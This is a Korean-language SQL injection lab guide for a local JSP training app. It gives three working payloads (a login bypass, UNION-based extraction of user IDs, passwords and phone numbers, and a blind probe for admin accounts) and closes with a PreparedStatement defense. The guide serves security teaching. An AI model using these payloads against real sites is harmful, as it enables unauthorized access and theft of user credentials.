# SQL Injection 실습 가이드

> **주의:** 격리된 실습 환경에서만 수행하십시오.

---

## 실습 1. 인증 우회 (login_proc.jsp)

### 목표
SQL Injection으로 비밀번호 없이 로그인

### 방법
1. `http://localhost:8080/test/Webcontent/login.jsp` 접속
2. 아이디 입력란에 다음 페이로드 입력:
   ```
   ' OR '1'='1' --
   ```
3. 비밀번호는 임의 값 입력 후 로그인 클릭

### 원리
취약한 쿼리:
```sql
SELECT * FROM user_db WHERE user_id='' OR '1'='1' --' AND user_pw='...'
```
WHERE 조건이 항상 참이 되어 첫 번째 레코드(관리자)로 로그인됨

---

## 실습 2. 데이터 추출 — UNION 기반 (list.jsp)

### 목표
게시판 검색 기능을 이용해 user_db 테이블 데이터 추출

### 방법
1. 게시판 목록 페이지 접속 후 검색어에 입력:
   ```
   %' UNION SELECT 1, user_id, user_pw, user_nm, user_phone FROM user_db --
   ```
2. 게시판 컬럼 수(no, title, user, regDate, count)에 맞게 컬럼 수 조정

### 원리
취약한 쿼리:
```sql
SELECT * FROM board WHERE title LIKE '%' UNION SELECT ... FROM user_db --%'
```

---

## 실습 3. 맹목적 SQL Injection (id_check.jsp)

### 목표
아이디 존재 여부로 DB 데이터 추론

### 방법
1. 회원가입 페이지에서 아이디 입력란에:
   ```
   ' OR (SELECT COUNT(*) FROM user_db WHERE user_auth='A') > 0 --
   ```
2. 응답("이미 사용 중인 아이디" 또는 "사용 가능한 아이디")으로 관리자 계정 존재 여부 확인

---

## 방어 방법 (학습 참고)

SQL Injection을 방어하려면 PreparedStatement를 사용해야 합니다:

```java
// 취약한 코드
String sql = "SELECT * FROM user_db WHERE user_id='" + id + "'";

// 안전한 코드
String sql = "SELECT * FROM user_db WHERE user_id=?";
PreparedStatement pstmt = conn.prepareStatement(sql);
pstmt.setString(1, id);
```
